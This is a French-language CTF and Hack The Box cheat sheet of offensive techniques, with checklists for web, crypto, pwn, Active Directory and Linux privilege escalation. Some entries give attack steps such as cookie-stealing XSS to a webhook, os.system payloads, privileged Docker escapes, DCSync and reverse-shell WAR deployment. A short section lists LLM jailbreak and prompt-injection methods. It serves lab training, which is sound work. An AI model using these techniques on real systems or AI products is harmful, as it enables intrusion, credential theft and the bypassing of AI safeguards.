- **Web** : PHP deserialization + log poisoning — `unserialize` sur cookie/session ; empoisonner logs puis LFI/include.
- **Web** : SSTI Java Velocity — moteur Java/templating ; payload `#set($x=...)` / CVE Velocity.
- **Web** : WAF SQLi contourné par chunked/obfuscation HTTP — WAF frontal ; chunked encoding, casse/commentaires SQL.
- **Crypto** : RSA petit exposant / facteur commun — plusieurs `(n,e,c)` ; gcd entre modules, racine e-ième.
- **Crypto** : Hash length extension — MAC `hash(secret||msg)` ; étendre le message avec hashpump en gardant la signature valide.
- **Crypto** : AES-ECB oracle byte-at-a-time — chiffrement déterministe par blocs ; aligner l'input, bruteforce octet par octet.
- **Crypto** : AES-CTR réutilisation de nonce — même nonce/compteur ; XOR des ciphertexts pour récupérer keystream/clair.
- **Crypto** : Rabin cryptosystem — exposant 2 / modulus composite ; racines carrées mod p,q, choisir la racine lisible.
- **Crypto** : Coppersmith sur bits connus de `p`/`d`/message — construire le polynôme puis LLL/Sage.
- **Crypto** : Courbe invalide / paramètre ECC faible — ECDH/ECDSA custom ; envoyer point hors courbe, récupérer le secret.
- **Crypto** : Merkle tree collision/preimage — structure arbre de hash ; manipuler feuilles/siblings pour forger une preuve.
- **Forensics** : Analyse mémoire Volatility — dump `.raw`/`.vmem` ; profiler, `pslist`, `netscan`, `cmdline`, `dumpfiles`.
- **Forensics** : Image Docker/couches — tar/image conteneur ; `docker history`, extraire layers, chercher secrets supprimés.
- **Forensics** : Règles Sigma/IOC hunting — logs/événements fournis ; mapper IOC vers Sigma, filtrer événements pertinents.
- **Forensics** : Macro VBA/OLE malveillante — document Office ; `olevba`/déobfuscation, extraire payload/URL/C2.
- **Forensics** : PCAP C2/exfil — gros pcap ; suivre streams TCP/HTTP/DNS, extraire objets, repérer beacon/reverse shell.
- **Reversing** : .NET décompilation/patch — binaire C# ; dnSpy/ILSpy, lire logique, patcher check ou extraire clé.
- **Reversing** : UPX/packing simple — entropie élevée/UPX ; `upx -d` puis analyse statique normale.
- **Reversing** : Angr exécution symbolique — contrainte d'input/chemin ; modéliser entrée, trouver état atteignant succès.
- **Reversing** : Python `.pyc`/bytecode — artefact Python compilé ; `pycdc`/`uncompyle6`/désassembler, récupérer algo.
- **Pwn** : ret2win/ret2libc basique — buffer sans canary/PIE simple ; écraser RIP/EIP vers `win` ou libc.
- **Pwn** : Heap tcache poisoning/feng shui — malloc/free UAF/double free ; empoisonner tcache pour allocation arbitraire.
- **Mobile** : APK décompilation statique — `.apk` ; JADX/apktool, chercher secrets, logique, endpoints.
- **Mobile** : Frida hook/bypass — détection root/pinning ; hook méthodes runtime, forcer retour true/désactiver pinning.
- **Mobile** : Smali patch/repack — contrôle côté client ; modifier smali, rebuild/sign/align, tester bypass.
- **Mobile** : React Native/Xamarin reversing — bundle JS ou DLL .NET ; extraire `index.android.bundle` ou décompiler DLL.
- **Hardware** : UART/console série — firmware/boîtier ; identifier TX/RX/GND, baudrate, obtenir shell/logs.
- **Hardware** : SPI/I2C dump flash — puce mémoire ; lire flash avec flashrom/analyseur logique, extraire FS/firmware.
- **Hardware** : Décodage logique/signal — capture `.sal`/`.vcd` ; décoder SPI/UART/I2C dans Logic Analyzer.
- **Hardware** : VHDL/Verilog logique — code HDL ; suivre portes/états, inverser condition de déverrouillage.
- **Hardware** : Hamming/ECC bits — flux bits avec erreur ; corriger avec Hamming(7,4) ou syndrome.
- **Misc** : Automatisation challenge interactif — service répétitif (hash/timing) ; script pwntools/socket pour répondre vite.
- **Misc** : Archives imbriquées/encodages en masse — fichier répété ; boucle extraction/décodage jusqu'au contenu final.
- **Stego** : zsteg/stegsolve LSB pixel — PNG/BMP suspect ; inspecter plans de bits, canaux RGB/alpha.
- **Stego** : Caractères non imprimables/Unicode — texte « vide » ; analyser espaces/zero-width, convertir en bits.
- **Stego** : Comparaison/diff images — deux images proches ; soustraire/blend, amplifier différences cachées.
- **Blockchain** : Lecture stockage/contrat — adresse contrat/source ; `cast`/RPC, lire storage, variables privées.
- **Blockchain** : Logique Solidity/overflow/reentrancy — contrat vulnérable ; repérer checks-effects-interactions, overflow ancien Solidity.
- **Blockchain** : Malléabilité signature/ECDSA/ERC-721 — vérif laxiste ; réutiliser `(r,s,v)` malléable pour bypass.
- **AI/ML** : Prompt injection/jailbreak LLM — chatbot avec garde-fous ; reformuler rôle, extraction indirecte, encodage du prompt.
- **AI/ML** : Contournement modèle/classifieur — filtre ML/image/texte ; perturber entrée, exemples adversariaux simples.
- **Transversal** : Automatiser l'itération — service web/crypto interactif ; script `requests`/pwntools pour tester hypothèses et extraire données.
- **Transversal** : Chaîner source + artefact — indice web/pcap/fichier ; pivoter LFI/backup/log vers secret, puis l'utiliser en crypto/auth.
- **Transversal** : Valider localement sur donnée réelle — reproduire avec fichier/pcap/instance fournie avant de conclure à un faux positif.

## Catalogue HTB : machines (checklist de couverture)

Source : index `machines/` de momenbasel (15 fiches détaillées + vecteurs par machine). Complète le catalogue `challenges/` ; techniques absentes des sections précédentes.

- **Windows/AD** : compte machine `*$` UAC 4128 / Pre-Windows 2000 Compatible Access — mot de passe = nom minuscule tronqué à 14 ; `GetADUsers`/rid-brute puis `getTGT`.
- **Windows/AD** : gMSA lisible (KDS root key + `PrincipalsAllowedToRetrieveManagedPassword`) — `gMSADumper` / `nxc ldap --gmsa` pour le hash NT du service.
- **Windows/AD** : authentification forcée MS-EFSRPC/PetitPotam → NTLM relay LDAPS `--delegate-access` pour écrire RBCD sur la cible.
- **Windows/AD** : `WriteSPN` sur compte de service — ajouter SPN sur le DC puis `Rubeus s4u /altservice:cifs` pour impersoner Administrator.
- **Windows/AD** : Server 2025 + dMSA / `msDS-DelegatedMSAState` — Bad Successor CVE-2025-53779, TGT avec PAC du prédécesseur puis DCSync.
- **Windows/AD** : ADCS template faible (ESC1/4/8/9/16) — `certipy find -vulnerable`, `req -upn Administrator`, `auth` PKINIT ; relay NTLM si ESC8.
- **Windows/AD** : `WriteOwner`/`GenericAll` sur CA ou groupe — shadow credentials/KeyCredentialLink, GPO writable, MS14-068, Golden SAML pour DA.
- **Windows/AD** : MSSQL avec `IMPERSONATE` — `sys.server_permissions`, `EXECUTE AS LOGIN`, lire la DB applicative au lieu d'attaquer le login initial.
- **Windows/AD** : forêts jumelées / NTLM off / RC4 off — `getST -k -aesKey` + S4U cross-realm, extraire la clé de trust, `ntpdate`/`faketime` avant Kerberos.
- **Windows/AD** : faciles/moyennes — AS-REP roast, Kerberoast, `cpassword` GPP, LAPS via LDAP, cracker un PFX pour WinRM.
- **Windows/AD** : partage SMB writable avec SCF/.lnk ou Outlook MonikerLink — vol NetNTLMv2, crack offline puis relay.
- **Windows/AD** : `SeBackupPrivilege`/Backup Operators/`SeManageVolume`/`SeImpersonate` — dump SAM/SYSTEM, GodPotato/RottenPotato/PrintNightmare/AlwaysInstallElevated.
- **Windows/AD** : archive uploadée → ZipSlip vers `%SystemRoot%` + DLL hijack ; variante WinRAR zipslip + UsoSvc.
- **Linux/privesc** : `sudo -l` sur script JSON/YAML ou `--custom-dir=*` — injection de chemin (`backy`, `facter`, `npbackup`) avant GTFOBins.
- **Linux/privesc** : SUID/script appelant un binaire sans chemin absolu — PATH hijack.
- **Linux/privesc** : `cap_setuid` sur Python/Perl — `capsh` / `setuid()` direct pour root.
- **Linux/privesc** : groupe `docker` dans `/etc/group` mais pas dans `id` — `newgrp docker` puis `docker run -v /:/host --privileged chroot /host`.
- **Linux/privesc** : API Docker TCP 2375 depuis le conteneur — `POST /containers/create` avec `Binds:["/:/host"]`, `Privileged:true`, puis `attach`.
- **Linux/privesc** : groupe LXD / NFS `no_root_squash` / `.Xauthority` — montage host, UID 0 distant, screenshot X11 pour mot de passe root.
- **Linux/privesc** : cron/systemd timer/logrotate/`.motd` exécuté par root — écrire le script cible ou race logrotate avant un kernel exploit.
- **Linux/privesc** : shell user + `ss -ltnp` — services root sur `127.0.0.1` (`eval()`, plugin loader, `notif.py`).
- **Linux/privesc** : distro niche/openSUSE — `/etc/os-release`, PAM `/etc/pam.d`, polkit, `pkexec` PwnKit CVE-2021-4034.
- **Linux/privesc** : `/proc` enum — gdbserver ou session `screen` root à détourner, pas seulement linpeas.
- **Web/API** : port 80/443 pauvre — fuzz `Host: FUZZ.<domaine>` (`flow.`, `vote.`, `deploy.`, `git.`), ajouter au `/etc/hosts`.
- **Web/API** : PHP `register_argc_argv=On` + `pearcmd.php` via LFI — argv injection pour écrire un `.tgz` dans le webroot.
- **Web/API** : champ JDBC contrôlé (NiFi `ExecuteSQL`, H2) — `INIT=CREATE ALIAS` ou `RUNSCRIPT FROM` pour RCE Java.
- **Web/API** : outil de polices/XML `.designspace` — fontTools varLib arbitrary file write ; nom de ZIP FontForge → command injection.
- **Web/API** : sudo Python plugin loader téléchargeant un wheel — setuptools `PackageIndex` path traversal CVE-2025-47273 vers `authorized_keys`.
- **Web/API** : injection XSLT — écrire un script ensuite exécuté par cron.
- **Web/API** : générateur LaTeX — `\input{/chemin}` pour file read ; gnuplot via cron SUID pour root.
- **Web/API** : ImageMagick metadata CVE-2022-44268 file read ; Binwalk PFS forgé CVE-2022-4510 RCE root.
- **Web/API** : mPDF/HTML injecté — `attachment://`/iframe file read ; Spring Boot Actuator — fuite du cookie de session.
- **Web/API** : XSS aveugle dans User-Agent/formulaire markdown — vol cookie admin ; XSS→CORS→CSRF pour créer compte admin.
- **Web/API** : champ `credential.name` WebAuthn rendu chez l'admin — XSS qui enregistre un authentificateur attaquant sur le compte admin.
- **Web/API** : IDOR mass-assignment `/admin/users/{id}` sur champ `role` — élévation avant path traversal du CMS.
- **Web/API** : credentials S3/MinIO en clair dans settings CMS — `aws --endpoint-url` pour lire le bucket de backups.
- **Web/API** : gateway Kafka « thin » — craft wire brut `ApiVersions`/`Produce`/`Fetch` pour lire topics internes.
- **Web/API** : Cypher injection — `LOAD CSV FROM` comme primitive SSRF HTTP depuis Neo4j.
- **Web/API** : SOAP/Apache CXF XOP Include — SSRF lecture de fichier.
- **Web/API** : PDO prepared statement avec identifiant entre backticks + `runkit_function_redefine` — SQLi et détournement de fonction d'auth.
- **Web/API** : WAF SQLi — encoder en Unicode en plus de chunked/casse/commentaires.
- **Web/API** : XML/SOAP désérialisant sans allowlist — XStream/Mirth CVE-2023-43208, BinaryFormatter, gadget Commons Collections.
- **Web/API** : ViewState ASP.NET non signé — désérialisation RCE, pas seulement décompilation .NET.
- **Crypto/Auth** : hash `pbkdf2:sha256:<iter>$<salt>$<hash>` — Werkzeug, `hashcat -m 10900`.
- **Crypto/Auth** : XOR multi-octets — apprendre le keystream depuis fichiers uploadés contrôlés puis déchiffrer le mot de passe SFTP.
- **Crypto/Auth** : script bash comparant un bcrypt — bug de comparaison de type à tester avant de cracker.
- **Crypto/Auth** : archive ZipCrypto — known-plaintext attack plutôt que brute force pur.
- **Forensics/Stégo** : dump mémoire KeePass — CVE-2023-32784 pour la passphrase ; mot de passe pixelisé — Depix.
- **Forensics/Stégo** : métadonnées XLSX/PDF — usernames pour spray avant d'attaquer le service applicatif.
- **Pwn/Exploit** : outil MCP/IA exposé (`/api/mcp/connect`) — `child_process.spawn` sans allowlist = RCE non authentifiée.
- **WiFi/Hardware** : handshake WPA2 — deauth + `hashcat -m 22000`.
- **WiFi/Hardware** : SSID enterprise — evil-twin `eaphammer`/hostapd-wpe, PEAP-MSCHAPv2, `hashcat -m 5500`, pivot VPN.
- **WiFi/Hardware** : WPS Pixie Dust ou IKE PSK sur UDP 500 — cracker le PSK pour accéder au réseau interne.
- **Transversal** : HAProxy/Gunicorn CL.TE — vol session admin, historique Gitea, puis IAM → Secrets Manager → KMS decrypt.
- **Transversal** : sortie réseau restreinte — tunneling ICMP en plus du DNS classique.
- **Réflexe** : fuzz vhost et remplir `/etc/hosts` dès le premier port 80/443, même si la page principale semble vide.
- **Réflexe** : après chaque pivot utilisateur, refaire `sudo -l`, `ss -ltnp`, `id`/`/etc/group` : droits dormants et services locaux apparaissent tard.
- **Réflexe** : sur machines 2025-2026, partir d'une CVE de framework récente + loader sudo avant d'envisager un kernel exploit.
- **Réflexe** : `.git` exposé et configs CMS (S3/MinIO, DB) = récolte de creds à faible coût, avant reverse long.
- **Réflexe** : lire `/etc/os-release` et la version exacte du service — Debian, openSUSE et FreeBSD ne partagent pas les mêmes chemins PAM/Polkit.

### Signaux supplémentaires du corpus intégral (27/11/2026)

| Signal | Réflexe |
|---|---|
| SSRF vers un health-check AJAX / port interne, schémas variés | tester `file://`, `gopher://`, `dict://`, puis parler à Redis via `gopher://…/_HSET`/`HGET` ; CVE-2022-0543 complète la chaîne |
| `.git` exposé ou URL d'API Git accessible | cloner sans credentials en clair ; CVE-2020-10977 via référence d'image Markdown en traversal ; scinder l'URL en hôte:port + chemin |
| Script Python de chiffrement fourni avec sortie à déchiffrer | réimplémenter l'inverse en local, reconstituer les flux (`pwn.b64d`), rejouer sur l'instance live |
| Sandbox Python avec filtre sur `_`, built-ins retirés | concaténation/`getattr`, énumérer `__subclasses__()`, placer le payload après un préfixe accepté via `type()` |
| Binaire non stripé, firmware, script Python emballé | `strings`, `pyinstxtractor.py` + `pycdc` en Docker, `[BitConverter]::ToString` pour la signature, Ghidra pour les Xrefs |
| Hash de binaire + chaîne XOR dans un `.vmem` + deux Base64 | `strings.exe -n 8 … \| findstr`, décoder `b64img` d'abord, MD5 puis mapping MITRE ATT&CK |
| Upload → SSRF → PHAR → overflow glibc | casser le hash d'archive avec `hashcat`, cloner le serveur vulnérable, exploit Python paramétré + tunnel chisel |
| RTF piégé servi avec un HTA | CVE-2017-0199 : générer le document puis `exiftool` pour identifier un contact exploitable |
| Partage public avec `.scf` déposé | forcer une connexion UNC, PowerView pour les SPN, kerberoasting, `lsadump::dcsync`, pass-the-hash |
| Liste de comptes fournie | `impacket-GetNPUsers -request -format hashcat`, BloodHound, crack mode 5600, vérifier la délégation avant `getST` |
| Chaîne hex dans `strings` d'une image + métadonnées lisibles | `strings`, `exiftool`, cracker le condensé, concaténer les couches Base64 puis convertir en hex |
| XSS réfléchi + endpoint d'upload WAV | réflexion `<img src=x onerror=…>` ; pour le WAV, calibrer le bypass de regex sur un serveur Express local avant Burp |

### Signaux CyLab Academy (27/11/2026)

| Signal | Réflexe |
|---|---|
| Menu « secret » à trouver dans un binaire avec format string | dumper la pile (`1:%lx…16:%lx`), reconvertir les mots hex en ASCII (`xxd -r -p | rev`), balayer les index |
| `scanf` puis `fgets` sans consommer le `\n` | le `fgets` lit une ligne vide : conserver le newline dans l'entrée et vérifier le compteur de tours |
| Le shell démarre mais n'exécute rien quand on pipe la commande | `scanf` a consommé le buffer stdio : passer en mode interactif après l'invite, avec timeout |
| `strcpy` sans limite dans un buffer heap suivi d'un callback | déborder le chunk pour remplacer le callback par `winner`, avec une adresse de données valide en argument |
| Leak libc affiché au démarrage + fonction gagnante cachée | dériver la base depuis l'offset connu (`objdump -T`), puis off-by-null + double free tcache |
| Canary dérivé d'un préfixe connu et offset inconnu | motif cyclique pour l'offset, `jmp rsp` + shellcode juste après |
| Binaire PIE avec fonction `win` et menu de routes | calculer `win` depuis la base PIE, repérer l'indice qui détourne le flux |
| Deux PDF de même SHA-1 avec suffixe imposé de 1000 octets | réutiliser des blocs de collision SHA-1 connus comme préfixe, ajouter le même suffixe des deux côtés |
| Oracle d'encryption sur un mot connu + chiffre affine modulo 26 | résoudre `a`,`b` ou brute-forcer les 312 clés valides et comparer à la sortie |
| Deux couples (chiffre, tag) ChaCha20-Poly1305 avec nonce réutilisé | `C1 XOR P1` donne le keystream, extraire la clé Poly1305 des 32 premiers octets puis forger le tag |
| Service qui compresse `secret+entrée` et révèle la longueur | oracle de compression : deviner octet par octet en retenant le préfixe qui réduit le plus la taille |
| Coffre blockchain débloqué par pré-image et bot victime | front-running : copier le calldata du bot dans le mempool et soumettre avec des frais plus élevés |

### Live CyLab `noted` — self-XSS + login CSRF + fenêtre nommée (27/11/2026)

- Signal : `/login` sans jeton CSRF, `/new` et `/report` protégés, notes rendues non échappées (`<%-` côté EJS), bot Puppeteer qui crée une note « flag » dans son propre compte puis ouvre l'URL soumise.
- Ne pas chercher à voler le cookie du bot : le bot change de compte avant d'exécuter le payload.
- Sequence : (1) créer un compte attaquant ; (2) stocker dans une note un script qui ne s'active que sur `?x` ; (3) soumettre à `/report` une URL `data:text/html,...` qui ouvre `/notes` du bot dans une fenêtre nommée `flag`, auto-soumet un formulaire `/login` vers le compte attaquant (`target="_blank"`), puis navigue vers `/notes?x` ; (4) le XSS récupère `window.open('', 'flag').document.body.innerText`.
- Exfiltrer sans Internet (le bot est souvent isolé) : depuis le XSS, `fetch('/new')` pour lire le jeton CSRF, puis `POST /new` avec le contenu lu dans la fenêtre `flag` ; relire la note « exfil » depuis le compte attaquant.
- Piège : garder la fenêtre nommée ouverte avant le login CSRF ; si on navigue cette fenêtre, la note du bot disparaît. `target="_blank"` sur le formulaire évite de couper le script courant.

### HTB Treecrypt — arbre binaire + licence + ChaCha20 (27/11/2026)

- Signal : binaire statique non PIE (`BASE = 0x400000`) avec table de nœuds `<IHH` (valeur, enfant0, enfant1) et deux racines ; le nœud `0` est un puits.
- Compter les chemins avec DP mémoïsée sur 96 niveaux ; s'il n'y a qu'un seul chemin valide, les bits de branche donnent la clé de licence (bit faible en premier, 12 octets).
- Dériver la clé ChaCha20 en parcourant les valeurs des nœuds du chemin : `rol(x ^ node_val, 7) - 0x61C88647`, puis accumuler dans 8 mots avec l'amorçage `0x5EED7EE5`.
- Constantes et ciphertext lus directement en `.rodata` ; un seul bloc ChaCha20 suffit pour 48 octets, puis `rstrip(b"\0")`.
- Si l'archive HTB refuse l'extraction, essayer le mot de passe d'archive standard des labs avant toute attaque sur le zip.

## Veille web 2026 : patterns supplémentaires

- **Web/JS** : minifié qui contient `//# sourceMappingURL=*.js.map` → récupérer le `.map`, lire `sourcesContent` ; les opérations sur tableaux se reconstruisent souvent en `reverse` → rotate-right → XOR avec clé dérivée du chemin.
- **Web/PHP** : PHAR gzip — si l'upload filtre `<?` avec `stripos`, gzip-compresser le PHAR : le stub est compressé, l'inclusion `phar://` décompresse et déclenche la désérialisation.
- **Web/PHP** : injection d'options `SoapClient` via query array (`?option[location]=...&option[uri]=...&data[...]`) ; préfixe null pour atteindre la classe, `from_xml=system`, WSDL contrôlé pour SSRF, sortie récupérée entre marqueurs.
- **Web/PHP** : gadget `logging.config.dictConfig` via SSRF `data:text/plain,` — payload `{"()":"os.system","command":"<CMD>"}` exécuté quand la config est lue.
- **Web/HTTP** : H2 console exposée + `anyRequest().authenticated()` → `/h2-console/login.do`, `jdbc:h2:mem:<nom>`, `user=sa`, puis `/h2-console/query.do` pour UPDATE direct ; tester aussi quantité négative / lost update.
- **Web/XSS** : stored XSS visant un bot admin — si `/api/init_csrf` existe, l'appeler d'abord pour obtenir cookies session + CSRF ; sinon utiliser un `<img src=x onerror>` court qui envoie `document.cookie` vers le webhook fourni, et surveiller toutes les IP du journal (le bot peut venir de localhost). Distinguer le cookie réel du cookie `_bak` et ignorer les faux flags placés dans des commentaires « système ».
- **Web/DOM** : DOMPurify avec `SANITIZE_DOM:false` → DOM clobbering : deux éléments `<a id="adminConfig">` forment une HTMLCollection, `.endpoint` résout le premier namedItem, un `<a id="next">` détourne le handler.
- **Web/Upload** : préfixe `data:image/...;base64,` contrôlé mais contenu décodé libre → écrire un `.php` et écraser `.htaccess` ; le contrôle porte sur l'en-tête, pas sur le payload.
- **Web/SQL** : filtre d'espace en SQLi → essayer `%0b` (tabulation verticale) comme séparateur de mots-clés ; comparer `and false union` / `and union` selon le backend.
- **Web/API** : resolver GraphQL qui expose un champ `token` sur l'auteur — déclencher forgot-password puis lire `{ announcements { author { token } } }`.
- **Web/DB** : backup/restore SQLite avec TOCTOU — trigger `AFTER UPDATE` qui réécrit le chemin après validation, puis seconde lecture vers fichier sensible ; `os.path.join(dir, '/flag')` ignore le premier argument.
- **Web/Go** : JSON Go avec clés dupliquées/casse différente + `data |= {"request":"login","token":ADMIN_TOKEN}` — l'override écrase le champ request avant l'autorisation.
- **Web/CLI** : filtre `-exec` mais `-execdir` autorisé, nom `flag` bloqué → `find ... -execdir cat '?'` avec `?` joker.
- **Crypto/XOR** : XOR cumulatif — si `strength` est un multiple pair de `n`, le masque s'annule après un cycle et le clair ressort directement.
- **Crypto/RSA** : oracle de parité LSB — `C' = C * pow(2,e,N) % N`, pair = plaintext < N/2 ; dichotomie avec `Fraction` de la borne.
- **Crypto/RSA** : filtre « flag absent du clair » — blinder `ct * pow(k,e,N)` puis diviser le résultat par `k` après déchiffrement.
- **Crypto/RSA** : `e` non premier avec `φ(N)` → `g=e*gcd` ; racine `e`-ème partielle modulo chaque facteur via `gcd(e,p-1)`, puis CRT sur les candidats.
- **Crypto/Shamir** : parts sans modulo — `y mod x = a0` car tous les autres termes sont multiples de `x` ; récupérer le secret avec une seule part si la borne est connue.
- **Crypto/LWE** : oracle sans bruit — envoi de `e_i` pour lire chaque bit du secret ; variante bruitée binaire → primal embedding LLL.
- **Crypto/Z3** : petite clé (128 bits) avec quelques contraintes connues → Z3, pas de factorisation.
- **Crypto/Hash** : `"0a"` et `"0A"` donnent les mêmes octets via `bytes.fromhex` — tester la casse pour forcer une collision de hash.
- **Crypto/Qiskit** : QPY version 13 — forcer `version=13` avant `qpy.load`, angles RY/U = bits de la clé.
- **Forensics/PCAP** : `TLS_RSA_WITH_AES_128_CBC_SHA` sans forward secrecy + clé privée dans l'archive → `tshark -o 'uat:rsa_keys:"<key>",""'`.
- **Forensics/MAVLink** : magic `0xFD`, UDP 14550 — `DATA_TRANSMISSION_HANDSHAKE` puis `ENCAPSULATED_DATA`, padding `0xFE`, reconstruction avec `pymavlink`.
- **Forensics/Radio** : Meshtastic PSK par défaut `AQ==` = zéro-padded, AES-128-CTR avec nonce `packetId LE + from LE + zéros`, texte en alphabet OTAN.
- **Forensics/Radio** : ZigBee `ZigBeeAlliance09` en UAT `zigbee_pc_keys` — cluster Level Control `0x0008` dont les valeurs sont des octets ASCII.
- **OSINT/GitHub** : secret dans un commit supprimé, absent de `git log` → Public Events API, récupérer le SHA de l'event `PushEvent`, puis GET `/repos/<owner>/<repo>/commits/<sha>` et lire le patch du `.env`.
- **OSINT/DNS** : typosquatting DNS pour exfiltration — sous-domaines encodant des données base32, reconstruction en WEBP avant lecture.
- **Reverse/Python** : pyc corrompu/leur — lire `marshal.loads` et les `co_consts` ; stégographie zero-width Unicode via StegCloak avec mot de passe rangé dans le docstring.
- **Reverse/VM** : bytecode threaded-code — `jmp QWORD PTR [rsi]` et constantes FNV1a sur le code de chaque handler pour retrouver la table de dispatch.
- **Reverse/ELF** : check caché dans `.init_array` avant `main` — `objdump -s -j .init_array` puis suivre le constructeur.
- **Reverse/Émul** : hooker PLT `strlen`/`cmp` sous Unicorn pour capturer la chaîne attendue au lieu de reverser toute la grille.
- **Pwn/Hardware** : QEMU VMState sans `n_counter` — `savevm`/`loadvm` rewind le LFSR mais pas le compteur ; prédiction `2*V_next - V_cur`.
- **Pwn/RNG** : `srand(time())` lent à la génération — précalculer `t..t+5` avant de se connecter, sinon le serveur est déjà passé à une autre graine.
- **Pwn/Format** : `%p` pour leak d'adresse `.bss`, puis `%8$s` pour déréférencer, overflow vers `step3`, shellcode dans mmap RWX.
- **Pwn/Heap** : arena allocator hijack — overflow dans la struct arena, `base='/bin/sh'`, `cursor=free@GOT-base`, signature write place `system` dans la GOT ; attention au `\n` de `fgets`.
- **Pwn/Race** : TOCTOU sur struct global — `path_len` vérifié puis `usleep(5000)` puis relecture ; overwrite partiel de 2 octets pour `win+1` et alignement stack, brute 1/256.
- **IA/LLM** : outil `calculator` qui fait `eval()` brut = RCE ; outil `flag` = leurre.
- **Misc/FFT** : 7 fréquences espacées de 500 Hz → fenêtres de 7 bits → ASCII.

### Compléments EcowasCTF 2026 (ALLAKORI)

- **Web/API** : URL d'API privée trouvée dans une ressource APK → remplacer hôte/port par l'instance publique ; `405 Allow:` donne la méthode, `415` le format JSON attendu.
- **Pwn/Race** : compteur non atomique (`tmp=shared; usleep(); shared=tmp+1`) → rejouer le binaire en boucle jusqu'à l'ordonnancement favorable, sans chercher d'overflow.
- **Reverse/Anti-debug** : sous GDB un anti-debug peut afficher un faux succès — patcher la routine en `xor eax,eax; ret` via `r2 -w` avant de conclure.
- **Reverse/Anti-debug** : `strace` révèle `ptrace(PTRACE_TRACEME)` → contourner avec un `.so` LD_PRELOAD qui stubbe `ptrace()` à 0, sans patcher le binaire.
- **Reverse/VM** : dispatch `switch(op & 0xf)` avec `(a<<1)^0x1b` = multiplication GF(2^8) type AES-SPN ; émuler la VM en Python puis inverser les opérations.
- **Reverse/Comparaison** : comparaisons en immédiats 64-bit au lieu de `strcmp` → reconstruire les blocs en inversant les octets (little-endian) ; chaînes visibles = leurres.
- **Reverse/State** : check à accumulateur OR (`orr wN,wM,wN`) → chaque octet doit donner zéro ; résoudre position par position avec charset en rejouant l'état.
- **Reverse/ARM64** : `mov`+`movk` forgent une constante 64-bit, `adrp`+`add` une adresse ; keystream régénéré tous les 8 octets par rotation×constante puis XOR du bloc.
- **Forensics/HTTP** : exfil chunkée — indexer les payloads hex par `c=` de l'URI, reconstruire, `clair=(octet ^ clé[i%len]) - index_chunk` ; déduire la clé du préfixe connu, un chunk peut être un leurre.
- **Forensics/QR** : QR morcelé — ancrer les 4 coins via finder patterns, ne permuter que les tuiles restantes (`5!` au lieu de `9!`), générer et scanner en masse avec `zbarimg`.
- **Forensics/PDF** : `pdftotext` coupe les mots → chercher `/Filter /FlateDecode`, extraire les blocs `stream`/`endstream` et `zlib.decompress` manuellement.
- **Forensics/Métadonnées** : lot de visuels identiques — trier par `GPSLongitude#` plutôt que par nom ; la donnée utile est dans `ImageDescription`.
- **Stego/PNG** : `pngcheck -v` repère les chunks non standards ; extraire par boucle longueur/type/données puis tester XOR répété avec clé thématique ; métadonnées/ZIP/LSB = leurres.
- **Stego/WAV** : parser les chunks RIFF à la main — un chunk custom reste invisible aux `strings` (octets non imprimables) ; clé XOR dans un commentaire de métadonnées.
- **Stego/SNOW** : flux base64 extrait qui décode vers une archive ZIP → `zip2john` + `john --wordlist=rockyou.txt`, au lieu de chercher OpenSSL.
- **Stego/zsteg** : cibler la ligne LSB contenant l'accolade ouvrante, ignorer la variante inversée `msb,Xy` ; César possible sur lettres seules, chiffres/séparateurs intacts.
- **Stego/Vigenère** : index de clé qui avance sur TOUS les caractères (chiffres, `_`, accolades) → CyberChef échoue sur non-lettres ; réécrire le déchiffrement, clé = mot culturel du titre.
- **Stego/Morse** : lisser en enveloppe (max absolu sur fenêtres ~10 ms) avant seuillage, sinon résonance = plusieurs signaux ; Morse perd casse → ROT13 puis brute force casse Base64 par blocs de 4.
- **Misc/César** : fautes de frappe intentionnelles — position 1-indexée donne le décalage (`s=pos%26`, `P=(C+s)%26`).
- **Misc/Numérales** : lexique inconnu fourni → additionner termes séparés par `+` puis `chr(total)` (vicésimal, pas décimal).
- **Misc/OSINT** : secret éclaté entre `.eml` et profils JSON — jeton = surnom d'équipe, année en chiffres romains sur badge, symbole final ; cibler l'identifiant cité dans le mail.
- **Misc/OSINT** : export de chat contradictoire — repérer la source qui répète « le document fait foi » ; autres mots de passe = leurres, son identifiant compose le dernier champ.

## `attack-paths.md` : compléments AD/privesc

- **AD/OSINT** : BloodHound — chemin ACL vers *Exchange Windows Permissions* → `WriteDACL` puis DCSync pour obtenir DA.
- **AD/Creds** : WinPEAS — clés AutoLogon `DefaultUserName`/`DefaultPassword` → creds réutilisables en WinRM.
- **AD/Creds** : attribut AD contenant un mot de passe en base64 — décoder l'attribut avant de chercher une faille applicative.
- **AD/VNC** : config TightVNC lue via SMB dans le registre → décrypter le mot de passe VNC, puis `ssh -L` vers le VNC en localhost pour bureau root.
- **AD/Creds** : Active Directory Recycle Bin — objet supprimé (compte temporaire) → récupérer son mot de passe et tester sa réutilisation sur Administrator.
- **AD/Enum** : Kerbrute pour énumérer les comptes avant AS-REP roast, notamment si `rpcclient` est filtré.
- **AD/ACL** : BloodHound `ForceChangePassword` → changer le mot de passe via RPC (`samr`) puis utiliser le compte cible.
- **AD/Offline** : partage de backup accessible → extraire `NTDS.dit` ou dumper LSASS, puis cracker hors-ligne les hashes de service.
- **AD/Kerberos** : `GenericWrite` sur un compte → targeted kerberoast (poser un SPN, récupérer/cracker le TGS) pour obtenir son shell.
- **AD/ADCS** : ESC7 (CA Officer) → certificat inter-domaines = Admin sur les deux domaines.
- **AD/Coercion** : injection MSSQL via `xp_dirtree` vers UNC attaquant → forcer NTLMv2 du compte de service, Responder puis crack.
- **Web/Version** : header `dev`/`nightly` → chercher le backdoor connu de cette build (ex. `User-Agentt` sur PHP 8.1.0-dev).
- **Web/Services** : Tomcat Manager joignable → creds par défaut + WAR reverse shell ; vérifier le compte de service (souvent SYSTEM).
- **Web/CGI** : `/cgi-bin/` + script appelable → Shellshock dans User-Agent (CVE-2014-6271) avant d'explorer ailleurs.
- **Recon/DNS** : `dig axfr <domaine>` → récupérer les sous-domaines oubliés avant de fuzzer les vhosts.
- **Web/Jenkins** : Script Console Groovy = RCE ; token d'API pour énumérer les comptes via l'API.
- **Web/Icinga** : SSRF/lecture de fichier → CVE-2022-24716 pour extraire des credentials de contrôleur de domaine.
- **Web/PWA** : PowerShell Web Access découvert → point d'appui Web pour exécuter des commandes et enchaîner les pivots.
- **Pwn/SMB** : Samba ancien → CVE-2007-2447 (username map script) RCE root dès que la version est connue.
- **Pwn/SMB** : `nmap --script smb-vuln-*` signale MS17-010 → EternalBlue shell SYSTEM.
- **Forensics/Memory** : fuite type Heartbleed → clé SSH privée (base64) dans le dump, puis connexion SSH.
